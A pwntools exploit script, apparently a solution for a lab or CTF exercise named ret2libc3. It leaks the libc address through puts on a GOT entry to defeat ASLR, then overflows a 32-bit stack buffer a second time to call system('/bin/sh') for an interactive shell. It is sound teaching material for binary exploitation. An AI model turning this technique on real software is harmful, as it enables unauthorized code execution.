#!/usr/bin/env python3
"""
实验 2A - ret2libc3
原理：system 与 "/bin/sh" 都不在程序里，且 ASLR 开启。第一次溢出调用
      puts(__libc_start_main@got) 泄露 libc 基址；第二次溢出调用
      system("/bin/sh")。
保护：No canary / NX enabled / No PIE / ASLR on
偏移：112 字节
注意：32 位 libc 路径可用环境变量 LIBC_I386 指定，默认系统路径。
"""
from pwn import *
from common import binary, libc_i386

context.arch = "i386"
context.os = "linux"
context.log_level = "info"

LIBC_PATH = libc_i386()


def main():
    elf = ELF(binary("ret2libc3"), checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    io = process(elf.path)

    puts_plt = elf.plt["puts"]
    libc_start_main_got = elf.got["__libc_start_main"]
    start_addr = elf.symbols["_start"]

    # 第一轮：puts(libc_start_main@got) -> 泄露地址 -> 回到 _start 再打一次
    payload = flat(
        [
            b"a" * 112,
            p32(puts_plt),
            p32(start_addr),
            p32(libc_start_main_got),
        ]
    )
    io.sendline(payload)
    io.recvuntil(b"Can you find it !?")
    leak = io.recvline().strip().ljust(4, b"\x00")
    libc_start_main_addr = u32(leak[:4])

    libc_base = libc_start_main_addr - libc.symbols["__libc_start_main"]
    system_addr = libc_base + libc.symbols["system"]
    binsh_addr = libc_base + next(libc.search(b"/bin/sh\x00"))
    log.success("libc base   = %#x", libc_base)
    log.success("system      = %#x", system_addr)
    log.success("/bin/sh     = %#x", binsh_addr)

    # 第二轮：system("/bin/sh")
    payload2 = flat(
        [b"a" * 112, p32(system_addr), p32(0xDEADBEEF), p32(binsh_addr)]
    )
    io.sendline(payload2)
    io.interactive()


if __name__ == "__main__":
    main()
